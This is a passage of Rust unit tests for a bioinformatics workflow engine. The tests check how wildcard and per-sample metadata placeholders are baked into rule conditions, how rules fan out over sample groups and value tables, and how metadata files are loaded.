        WorkflowConfig::bake_wildcard_when(
            "{wildcard.unbound_key} == 'x' || wildcard.input_type == 'srr'",
            &combo
        ),
        "{wildcard.unbound_key} == 'x' || 'srr' == 'srr'"
    );
    // `len(...)` context: a bound value must be a quoted literal so the
    // evaluator counts its characters, not the length of `true`/`false`.
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("len(wildcard.input_type) == 3", &combo),
        "len('srr') == 3"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("len({wildcard.input_type}) > 3", &combo),
        "len('srr') > 3"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("len({ wildcard.input_type }) == 3", &combo),
        "len('srr') == 3"
    );
    // Text inside quoted literals is data, never a reference.
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("wildcard.input_type == 'wildcard.input_type'", &combo),
        "'srr' == 'wildcard.input_type'"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("file_exists('x-wildcard.sample.txt')", &combo),
        "file_exists('x-wildcard.sample.txt')"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when(
            "config.gate && 'wildcard.feature' == 'wildcard.feature'",
            &combo
        ),
        "config.gate && 'wildcard.feature' == 'wildcard.feature'"
    );
    // Every baked kept-instance form re-evaluates as intended with no
    // wildcard context (empty config map).
    let empty = HashMap::new();
    for (baked, expected) in [
        ("'srr' == 'srr'", true),
        ("'srr' != 'fastq'", true),
        ("true", true),
        ("!true", false),
        ("!false", true),
        ("len('srr') == 3", true),
        ("len('srr') > 3", false),
    ] {
        assert_eq!(
            crate::executor::process::evaluate_condition(baked, &empty),
            expected,
            "baked form {baked:?} must evaluate {expected}"
        );
    }
}

#[test]
fn bake_wildcard_when_handles_values_containing_both_quote_types_in_braces() {
    let mut combo = crate::wildcard::WildcardValues::new();
    combo.insert("label".to_string(), "it's \"quoted\"".to_string());
    // #537: the wrapper double quote is doubled so the evaluator's
    // strip_quotes round-trips the value from a braced operand too.
    let baked = WorkflowConfig::bake_wildcard_when("{wildcard.label} != ''", &combo);
    assert_eq!(baked, "\"it's \"\"quoted\"\"\" != ''");
    assert!(
        crate::executor::process::evaluate_condition(&baked, &HashMap::new()),
        "baked predicate must evaluate true: {baked}"
    );
    let empty = crate::wildcard::WildcardValues::new();
    let baked_empty = WorkflowConfig::bake_wildcard_when("{wildcard.label} != ''", &empty);
    assert_eq!(baked_empty, "{wildcard.label} != ''");
    assert!(!crate::executor::process::evaluate_condition(
        &baked_empty,
        &HashMap::new()
    ));
}

#[test]
fn bake_wildcard_when_braced_or_gate_does_not_fall_through_to_default_yes() {
    // Regression pin for issue #1717: `{wildcard.sample} == 'control'`
    // used to be rewritten to `{'tumor'} == 'control'` (braces left
    // behind), which the evaluator failed to parse and defaulted to YES
    // — running the gated rule even though the gate was false.
    let dir = tempfile::tempdir().expect("tempdir");
    let mut tumor = crate::wildcard::WildcardValues::new();
    tumor.insert("sample".to_string(), "tumor".to_string());
    let mut control = crate::wildcard::WildcardValues::new();
    control.insert("sample".to_string(), "control".to_string());

    let when = "{wildcard.sample} == 'control' || file_exists('{sample}.skip')";
    let baked_tumor = WorkflowConfig::bake_wildcard_when(when, &tumor);
    assert_eq!(
        baked_tumor,
        "'tumor' == 'control' || file_exists('{sample}.skip')"
    );
    assert!(
        !crate::executor::process::evaluate_condition_with_wildcards_and_base_dir(
            &baked_tumor,
            &HashMap::new(),
            &HashMap::new(),
            Some(dir.path()),
        ),
        "a false braced gate must stay false at re-check, not default Yes"
    );

    let baked_control = WorkflowConfig::bake_wildcard_when(when, &control);
    assert_eq!(
        baked_control,
        "'control' == 'control' || file_exists('{sample}.skip')"
    );
    assert!(
        crate::executor::process::evaluate_condition_with_wildcards_and_base_dir(
            &baked_control,
            &HashMap::new(),
            &HashMap::new(),
            Some(dir.path()),
        )
    );
}

#[test]
fn braced_wildcard_when_fan_out_drops_non_matching_group_at_plan_time() {
    // End-to-end expansion pin: a sample group whose bound `input_type`
    // does not match the braced comparison is dropped at plan time, and
    // the kept instance's `when` is baked to a form that re-evaluates
    // true with no wildcard context (so execution does not veto it).
    let dir = tempfile::tempdir().expect("tempdir");
    let toml = r#"
        [workflow]
        name = "t"

        [[sample_groups]]
        name = "sra_cohort"
        samples = ["s1"]
        [sample_groups.metadata]
        input_type = "srr"

        [[sample_groups]]
        name = "fastq_cohort"
        samples = ["f1"]
        [sample_groups.metadata]
        input_type = "fastq"

        [[rules]]
        name = "download"
        input = []
        output = ["raw/{sample}.fq"]
        when = "{wildcard.input_type} == 'srr'"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.set_base_dir(Some(dir.path()));
    config.expand_wildcards().unwrap();

    let names: Vec<String> = config.rules.iter().map(|r| r.name.clone()).collect();
    assert_eq!(names, vec!["download_sra_cohort_s1".to_string()]);
    let baked = config.rules[0].when.as_deref().expect("when survives");
    assert_eq!(baked, "'srr' == 'srr'");
    assert!(
        crate::executor::process::evaluate_condition_with_wildcards_and_base_dir(
            baked,
            &HashMap::new(),
            &HashMap::new(),
            Some(dir.path()),
        )
    );
}

#[test]
fn when_wildcard_scope_only_filters_when_referencing_wildcards() {
    // Conditions without `wildcard.` references keep the legacy
    // execution-time flow: the instance survives expansion (it will be
    // marked "condition evaluated to false" at execution).
    let toml = r#"
        [workflow]
        name = "t"

        [config]
        gate = false

        [[pairs]]
        pair_id = "p1"
        experiment = "t1"
        control = "n1"

        [[rules]]
        name = "config_gated"
        input = ["reads/{pair_id}.fq"]
        output = ["out/{pair_id}.bam"]
        when = "config.gate"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    assert_eq!(config.rules.len(), 1, "config-only when survives expansion");
    assert_eq!(config.rules[0].name, "config_gated_p1");
}

#[test]
fn values_unused_tables_leave_rules_unchanged() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]
        "#,
        r#"
        [[rules]]
        name = "plain"
        input = ["reads/in.fq"]
        output = ["out.txt"]
        shell = "cat {input[0]} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.rules.len(), 1);
    assert_eq!(config.rules[0].name, "plain");
}

#[test]
fn values_duplicate_table_names_rejected() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades"]

        [[values]]
        name = "assembler"
        values = ["megahit"]
        "#,
        r#"
        [[rules]]
        name = "plain"
        shell = "echo hi"
        "#,
    );
    // Issue #760: parse/validate catches it before expansion.
    let err = WorkflowConfig::parse(&toml).expect_err("parse must reject");
    assert!(err.to_string().contains("duplicate [[values]] table"));
}

#[test]
fn values_colliding_with_builtin_wildcard_rejected() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "sample"
        values = ["A", "B"]
        "#,
        r#"
        [[rules]]
        name = "plain"
        shell = "echo hi"
        "#,
    );
    // Issue #760: parse/validate rejects — both the CLI and the web plan
    // path call parse, so the reserved-name collision can no longer reach
    // a spawned run.
    let err = WorkflowConfig::parse(&toml).expect_err("parse must reject");
    assert!(
        err.to_string()
            .contains("collides with a built-in wildcard")
    );
}

#[test]
fn values_empty_table_rejected() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = []
        "#,
        r#"
        [[rules]]
        name = "plain"
        shell = "echo hi"
        "#,
    );
    // Issue #760: parse/validate catches it before expansion.
    let err = WorkflowConfig::parse(&toml).expect_err("parse must reject");
    assert!(err.to_string().contains("has no values"));
}

#[test]
fn unbound_values_namespace_keeps_rule_unchanged() {
    // `{values.assembler}` without a matching [[values]] table: rule is
    // kept as-is (a warning is emitted; never an error).
    let toml = values_workflow(
        "",
        r#"
        [[rules]]
        name = "plain"
        input = ["reads/{values.assembler}/in.fq"]
        output = ["out.txt"]
        shell = "echo {values.assembler}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.rules.len(), 1);
    assert_eq!(config.rules[0].name, "plain");
    assert_eq!(
        config.rules[0].input.to_vec(),
        vec!["reads/{values.assembler}/in.fq"]
    );
}

// ---------------------------------------------------------------------------
// Sample metadata table + {meta.<column>} namespace (issue #227 item 2)
// ---------------------------------------------------------------------------

/// Write a `metadata_file` (samples.tsv) plus the given sample groups and
/// rules into a tempdir; returns the tempdir and the workflow path.
fn metadata_workflow(
    metadata_tsv: &str,
    sample_groups: &str,
    rules: &str,
) -> (tempfile::TempDir, std::path::PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("samples.tsv"), metadata_tsv).unwrap();
    let workflow_path = dir.path().join("meta.oxoflow");
    std::fs::write(
        &workflow_path,
        format!(
            r#"
        [workflow]
        name = "meta"
        metadata_file = "samples.tsv"

        {sample_groups}
        {rules}
        "#
        ),
    )
    .unwrap();
    (dir, workflow_path)
}

#[test]
fn values_fanout_when_meta_reference_filters_not_phantoms() {
    // The [[values]] fan-out branch gates `when` on `{meta.` too. A
    // values-only combo carries no sample-like binding
    // (sample/pair_id/experiment/control), so the metadata row cannot
    // resolve and the gate closes for every instance. Before the fix the
    // raw `{meta.endedness}` token reached the evaluator's default-true
    // fallback and phantom instances survived planning.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tendedness\nS1\tSE\nS2\tPE\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[rules]]
        name = "assemble"
        input = ["reads/{assembler}/in.fq"]
        output = ["contigs/{assembler}/out.fa"]
        shell = "{assembler} -o {output[0]} {input[0]}"
        when = "{meta.endedness} == 'SE'"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    let survivors: Vec<&str> = config
        .rules
        .iter()
        .map(|r| r.name.as_str())
        .filter(|n| n.starts_with("assemble"))
        .collect();
    assert!(
        survivors.is_empty(),
        "values-only combos cannot resolve a metadata row — no instance may survive the gate, got {survivors:?}"
    );
}

#[test]
fn meta_only_input_output_fans_out_over_sample_groups() {
    // Issue #1078 F1 (live): the per-sample TRUST4 rule carried its BAM path
    // and output name as `{meta.*}` only — no `{sample}` in input/output —
    // so the old trigger set missed it, the rule ran once, and the literal
    // `{meta.bam_genomic}` reached the tool. A metadata reference in a
    // fan-out trigger field is itself a sample-domain binding.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbam_genomic\tcase_id\nS1\t/data/S1.bam\tC1\nS2\t/data/S2.bam\tC2\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "trust4"
        input = ["{meta.bam_genomic}"]
        output = ["calls/{meta.case_id}.tsv"]
        shell = "trust4 {input[0]} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    let trust4: Vec<&crate::rule::Rule> = config
        .rules
        .iter()
        .filter(|r| r.name.starts_with("trust4"))
        .collect();
    assert_eq!(
        trust4.len(),
        2,
        "one instance per sample: {:?}",
        config.rules.iter().map(|r| &r.name).collect::<Vec<_>>()
    );
    let mut inputs: Vec<String> = trust4.iter().flat_map(|r| r.input.to_vec()).collect();
    inputs.sort();
    assert_eq!(inputs, vec!["/data/S1.bam", "/data/S2.bam"]);
    let mut outputs: Vec<String> = trust4.iter().flat_map(|r| r.output.to_vec()).collect();
    outputs.sort();
    assert_eq!(outputs, vec!["calls/C1.tsv", "calls/C2.tsv"]);
}

#[test]
fn meta_in_input_only_does_not_clone_a_constant_output() {
    // The meta-implied fan-out keys on OUTPUT (issue #1078 F1): an
    // input-only meta reference with a constant declared output must stay a
    // single instance — cloning it would race N instances on one path. With
    // multiple metadata rows there is no row to choose, so the token stays
    // LITERAL for the execution-time gate (H1), never silently empty.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbam_genomic\nS1\t/data/S1.bam\nS2\t/data/S2.bam\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "report"
        input = ["{meta.bam_genomic}"]
        output = ["report.tsv"]
        shell = "report {input[0]} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(
        config.rules.len(),
        1,
        "a constant output must not be cloned by an input-only meta reference"
    );
    assert_eq!(
        config.rules[0].input.to_vec(),
        vec!["{meta.bam_genomic}"],
        "an unresolvable meta token must reach the execution gate, not render empty"
    );
}

#[test]
fn singleton_meta_rule_reads_a_single_row_constant() {
    // A deliberate one-instance rule (`singleton = true`) with a one-row
    // metadata table is an unambiguous constant read: `{meta.<column>}`
    // resolves to that row's value (issue #1078 H1 — the issue's "constant
    // metadata column" pattern).
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbatch\nS1\tB1\n",
        "",
        r#"
        [[rules]]
        name = "report"
        singleton = true
        output = ["report.txt"]
        shell = "echo {meta.batch} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.rules.len(), 1);
    let rule = &config.rules[0];
    assert_eq!(rule.shell.as_deref(), Some("echo B1 > {output[0]}"));
}

#[test]
fn multi_row_meta_without_a_domain_stays_literal_for_the_gate() {
    // With several metadata rows and no sample-like binding there is no
    // unambiguous value: the token must survive to the execution-time gate
    // (fatal, even for `singleton = true`) instead of silently
    // becoming an empty CLI argument (issue #1078 H1).
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbatch\nS1\tB1\nS2\tB2\n",
        "",
        r#"
        [[rules]]
        name = "report"
        singleton = true
        output = ["report.txt"]
        shell = "echo {meta.batch} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.rules.len(), 1);
    assert_eq!(
        config.rules[0].shell.as_deref(),
        Some("echo {meta.batch} > {output[0]}"),
        "the gate must see the literal token"
    );
}

#[test]
fn unkeyed_meta_outputs_do_not_fan_out() {
    // Issue #1078 H5: two samples sharing a metadata value must not fan
    // out onto one output path. The output meta tokens are not unique, so
    // the rule stays a single instance and W041 reports the unbound token.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbam_genomic\tbatch\nS1\t/data/S1.bam\tB1\nS2\t/data/S2.bam\tB1\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "merge"
        input = ["{meta.bam_genomic}"]
        output = ["batch_{meta.batch}.tsv"]
        shell = "merge {input[0]} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    let merge: Vec<&crate::rule::Rule> = config
        .rules
        .iter()
        .filter(|r| r.name.starts_with("merge"))
        .collect();
    assert_eq!(
        merge.len(),
        1,
        "a non-unique meta output must not be cloned into racing instances"
    );
    assert!(
        merge[0]
            .output
            .iter()
            .any(|pattern| pattern.contains("{meta.")),
        "the gate must see the literal meta token: {:?}",
        merge[0].output.to_vec()
    );
}

#[test]
fn values_branch_does_not_silently_empty_meta() {
    // Issue #1078 R3: a values-only combo has no sample-like binding, so a
    // `{meta.*}` reference must stay LITERAL for the execution gate —
    // substituting empty would silently run with an empty argument.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbatch\nS1\tB1\nS2\tB2\n",
        "",
        r#"
        [[values]]
        name = "chr"
        values = ["1"]

        [[rules]]
        name = "out"
        input = ["reads/{chr}.fq"]
        output = ["out_{chr}_{meta.batch}.txt"]
        shell = "echo {chr}-{meta.batch} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.rules.len(), 1);
    assert_eq!(
        config.rules[0].shell.as_deref(),
        Some("echo 1-{meta.batch} > {output[0]}"),
        "the meta token must survive to the gate"
    );
    assert_eq!(
        config.rules[0].output.to_vec(),
        vec!["out_1_{meta.batch}.txt"],
        "the output token must survive to the output-path gate"
    );
}

#[test]
fn meta_fan_out_requires_the_values_dimension_to_be_keyed() {
    // Issue #1078 R8: the values table multiplies the instances; an output
    // that does not carry its key would still collide, so the meta-implied
    // fan-out is not inferred. The values branch runs and leaves the meta
    // token literal for the gate.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbam_genomic\tcase_id\nS1\t/data/S1.bam\tC1\nS2\t/data/S2.bam\tC2\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[values]]
        name = "chr"
        values = ["1", "2"]

        [[rules]]
        name = "out"
        input = ["reads/{chr}.fq"]
        output = ["out_{meta.case_id}.txt"]
        shell = "echo {chr}-{meta.case_id} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    let outs: Vec<&crate::rule::Rule> = config
        .rules
        .iter()
        .filter(|rule| rule.name.starts_with("out"))
        .collect();
    assert_eq!(outs.len(), 2, "one instance per values entry");
    for rule in outs {
        assert!(
            rule.output.iter().any(|pattern| pattern.contains("{meta.")),
            "an unkeyed values dimension must not bake the meta output: {:?}",
            rule.output.to_vec()
        );
    }
}

#[test]
fn scatter_with_meta_output_is_not_double_expanded() {
    // Issue #1078 R9: a scatter over a metadata lookup key binds
    // `{meta.*}` in its own pass, one instance per scatter value. The
    // meta-implied group domain must not also clone the rule — that would
    // scatter every clone and declare each output twice.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tcase_id\nS1\tC1\nS2\tC2\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "report"
        output = ["out/{meta.case_id}.txt"]
        shell = "echo report >> {output[0]}"
        scatter = { variable = "sample", values = ["S1", "S2"] }
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let unbound = config.unbound_sample_domain_tokens(&config.rules[0].clone());
    assert!(
        unbound.is_empty(),
        "a scatter over a metadata key binds {{meta.*}} for W041: {unbound:?}"
    );
    config.expand_wildcards().unwrap();
    let mut outs: Vec<String> = config
        .rules
        .iter()
        .map(|rule| rule.output.to_vec().join(","))
        .collect();
    outs.sort();
    assert_eq!(
        outs,
        vec!["out/C1.txt".to_string(), "out/C2.txt".to_string()],
        "exactly one instance per scatter value, with no duplicates"
    );
}

#[test]
fn singleton_opts_out_of_meta_implied_fan_out() {
    // `singleton = true` keeps a meta-only rule at one instance even when a
    // sample domain exists.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tbam_genomic\nS1\t/data/S1.bam\nS2\t/data/S2.bam\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "report"
        singleton = true
        output = ["report.txt"]
        shell = "echo {meta.unknown_column} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.rules.len(), 1, "singleton must not fan out");
}

#[test]
fn placeholder_gate_env_spellings_are_parsed() {
    // Issue #1078 F2: the operator escape hatch accepts the usual boolean
    // spellings; anything else falls through to the workflow/default value
    // (a typo must never silently disable the gate).
    for raw in ["0", "false", "no", "off", " OFF "] {
        assert_eq!(parse_env_switch(raw), Some(false), "{raw:?}");
    }
    for raw in ["1", "true", "yes", "on", " On "] {
        assert_eq!(parse_env_switch(raw), Some(true), "{raw:?}");
    }
    for raw in ["", "all", "strict", "2"] {
        assert_eq!(parse_env_switch(raw), None, "{raw:?}");
    }
}

#[test]
fn metadata_file_loads_tsv_rows_into_config() {
    // `[workflow] metadata_file` loads a per-sample table: the first column
    // is the sample id (matching `{sample}` values), the remaining columns
    // are arbitrary keys addressed as `{meta.<column>}`.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tendedness\tadapters\nS1\tSE\tAGATCGGAAG\nS2\tPE\t\n",
        r#"
        [[sample_groups]]
        name = "control"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "trim"
        input = ["raw/{sample}_R1.fastq.gz"]
        output = ["trimmed/{sample}.fq"]
        shell = "cutadapt -a {meta.adapters}"
        "#,
    );
    let config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let s1 = config.metadata.get("S1").expect("S1 row");
    assert_eq!(s1.get("endedness").map(String::as_str), Some("SE"));
    assert_eq!(s1.get("adapters").map(String::as_str), Some("AGATCGGAAG"));
    let s2 = config.metadata.get("S2").expect("S2 row");
    assert_eq!(s2.get("endedness").map(String::as_str), Some("PE"));
    assert_eq!(s2.get("adapters"), Some(&String::new()));
}

#[test]
fn metadata_file_accepts_csv_and_json() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("samples.csv"),
        "sample,endedness\nS1,SE\nS2,PE\n",
    )
    .unwrap();
    let workflow_path = dir.path().join("csv.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "meta-csv"
        metadata_file = "samples.csv"
        "#,
    )
    .unwrap();
    let config = WorkflowConfig::from_file(&workflow_path).unwrap();
    assert_eq!(config.metadata["S1"]["endedness"], "SE");

    std::fs::write(
        dir.path().join("samples.json"),
        r#"[{"sample": "S1", "endedness": "SE"}, {"sample": "S2", "endedness": "PE"}]"#,
    )
    .unwrap();
    let workflow_path = dir.path().join("json.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "meta-json"
        metadata_file = "samples.json"
        "#,
    )
    .unwrap();
    let config = WorkflowConfig::from_file(&workflow_path).unwrap();
    assert_eq!(config.metadata["S2"]["endedness"], "PE");
}

#[test]
fn metadata_file_missing_errors() {
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("missing.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "meta"
        metadata_file = "nope.tsv"
        "#,
    )
    .unwrap();
    let err = WorkflowConfig::from_file(&workflow_path).unwrap_err();
    assert!(err.to_string().contains("nope.tsv"));
}

#[test]
fn bake_meta_when_treats_len_and_comparisons_as_operand_positions() {
    // Issue #1717 follow-up: `{meta.<col>}` in a `len(...)` operand or a
    // comparison bakes to a quoted literal so the evaluator compares it —
    // before, `len({meta.k})` baked to `len(true)`/`len(false)` (always
    // false) and a baked quoted threshold failed numeric parsing.
    let mut table = crate::wildcard::MetadataTable::new();
    table.insert(
        "S1".to_string(),
        HashMap::from([
            ("k".to_string(), "2".to_string()),
            ("group".to_string(), "SE".to_string()),
            ("flag".to_string(), "0".to_string()),
        ]),
    );
    let mut combo = HashMap::new();
    combo.insert("sample".to_string(), "S1".to_string());

    assert_eq!(
        WorkflowConfig::bake_meta_when("len({meta.k}) == 1", &table, &combo),
        "len('2') == 1"
    );
    assert_eq!(
        WorkflowConfig::bake_meta_when("len(config.sets) >= {meta.k}", &table, &combo),
        "len(config.sets) >= '2'"
    );
    assert_eq!(
        WorkflowConfig::bake_meta_when("{meta.k} == len('ab')", &table, &combo),
        "'2' == len('ab')"
    );
    // Truthiness positions stay true/false.
    assert_eq!(
        WorkflowConfig::bake_meta_when("{meta.group}", &table, &combo),
        "true"
    );
    assert_eq!(
        WorkflowConfig::bake_meta_when("{meta.flag}", &table, &combo),
        "false"
    );
    // Missing column closes the gate in both shapes.
    assert_eq!(
        WorkflowConfig::bake_meta_when("len({meta.missing}) == 0", &table, &combo),
        "len('') == 0"
    );
    assert_eq!(
        WorkflowConfig::bake_meta_when("{meta.missing} == 'x'", &table, &combo),
        "'' == 'x'"
    );
    // Text inside quoted literals is data, never a reference.
    assert_eq!(
        WorkflowConfig::bake_meta_when("{meta.k} == '{meta.k}'", &table, &combo),
        "'2' == '{meta.k}'"
    );
    // The baked forms evaluate as intended with no wildcard/meta context.
    let config = HashMap::from([(
        "sets".to_string(),
        toml::Value::Array(vec![
            toml::Value::String("a".to_string()),
            toml::Value::String("b".to_string()),
        ]),
    )]);
    for (baked, expected) in [
        ("len('2') == 1", true),
        ("len(config.sets) >= '2'", true),
        ("len('') == 0", true),
    ] {
        assert_eq!(
            crate::executor::process::evaluate_condition(baked, &config),
            expected,
            "baked form {baked:?} must evaluate {expected}"
        );
    }
}

#[test]
fn plan_time_when_meta_threshold_filters_len_comparison_instances() {
    // Issue #1717 follow-up: a per-instance `{meta.k}` threshold baked into
    // a quoted literal compares numerically against len(config.sets) instead
    // of failing closed and dropping every instance.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tk\nS1\t1\nS2\t3\n",
        r#"
        [config]
        sets = ["a", "b"]

        [[sample_groups]]
        name = "grp"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "deep"
        input = ["raw/{sample}.fq"]
        output = ["deep/{sample}.txt"]
        shell = "touch {output[0]}"
        when = "len(config.sets) >= {meta.k}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let names: Vec<_> = config.rules.iter().map(|r| r.name.as_str()).collect();
    // S1: 2 >= 1 keeps; S2: 2 >= 3 drops.
    assert_eq!(names, vec!["deep_grp_S1"]);
}

#[test]
fn plan_time_when_meta_len_operand_counts_value_characters() {
    // Issue #1717 follow-up: `len({meta.k})` counts the metadata value's
    // characters (quoted literal), not the length of `true`/`false`: a
    // one-character value opens the gate, a two-character value closes it.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tk\nS1\t2\nS2\t33\n",
        r#"
        [[sample_groups]]
        name = "grp"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "as"
        input = ["raw/{sample}.fq"]
        output = ["as/{sample}.txt"]
        shell = "touch {output[0]}"
        when = "len({meta.k}) == 1"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let names: Vec<_> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, vec!["as_grp_S1"]);
}

#[test]
fn plan_time_when_meta_only_gate_filters_instances() {
    // A `when` referencing ONLY `{meta.<col>}` must be decided at plan
    // time. The raw token would otherwise hit the evaluator's default-true
    // fallback and phantom instances survive planning (rnaseq-star's
    // `{meta.sra} != ''` gate). Empty and missing values close the gate;
    // a non-empty value opens it — plan-time instance set must equal the
    // runtime verdict.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\trun_qc\nS1\tyes\nS2\t\n",
        r#"
        [[sample_groups]]
        name = "grp"
        samples = ["S1", "S2", "S3"]
        "#,
        r#"
        [[rules]]
        name = "qc"
        input = ["raw/{sample}.fq"]
        output = ["qc/{sample}.txt"]
        shell = "touch {output[0]}"
        when = "{meta.run_qc} != ''"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let names: Vec<_> = config
        .rules
        .iter()
        .map(|r| r.name.as_str())
        .collect::<Vec<_>>();
    // S2 has an empty run_qc value and S3 has no row — both gates close.
    assert_eq!(names, vec!["qc_grp_S1"]);
}

#[test]
fn plan_time_when_mixed_wildcard_and_meta_gate_bakes_both() {
    // A `when` mixing `wildcard.<key>` and `{meta.<col>}` must bake BOTH
    // namespaces before plan-time evaluation: the wildcard binding comes
    // from group metadata, the {meta.} value from the metadata_file row.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\trun_qc\nS1\tyes\nS2\t\n",
        r#"
        [[sample_groups]]
        name = "grp"
        samples = ["S1", "S2"]
        metadata = { input_type = "fastq" }
        "#,
        r#"
        [[rules]]
        name = "qc"
        input = ["raw/{sample}.fq"]
        output = ["qc/{sample}.txt"]
        shell = "touch {output[0]}"
        when = "wildcard.input_type == 'fastq' && {meta.run_qc} != ''"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let names: Vec<_> = config
        .rules
        .iter()
        .map(|r| r.name.as_str())
        .collect::<Vec<_>>();
    assert_eq!(names, vec!["qc_grp_S1"]);
}

#[test]
fn meta_namespace_expands_in_shells_per_sample() {
    // rnaseq-star-style per-unit lookup: a metadata column feeds a shell
    // flag, resolved per instance from the instance's `{sample}` binding.
    // A column that exists but is empty on a row renders ""; a column no
    // row defines renders "" too.
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tadapters\textra\nS1\tAGATCGGAAG\t--clip-r1 5\nS2\tCTGTCTCTTA\t\n",
        r#"
        [[sample_groups]]
        name = "control"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "trim"
        input = ["raw/{sample}_R1.fastq.gz"]
        output = ["trimmed/{sample}.fq"]
        shell = "cutadapt -a {meta.adapters} {meta.extra}"

        [[rules]]
        name = "qc"
        input = ["trimmed/{sample}.fq"]
        output = ["qc/{sample}.txt"]
        shell = "check {meta.unknown_column}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();

    let s1 = config
        .rules
        .iter()
        .find(|r| r.name == "trim_control_S1")
        .expect("S1 instance");
    assert_eq!(
        s1.shell.as_deref(),
        Some("cutadapt -a AGATCGGAAG --clip-r1 5")
    );
    let s2 = config
        .rules
        .iter()
        .find(|r| r.name == "trim_control_S2")
        .expect("S2 instance");
    // Empty cell on the row renders empty.
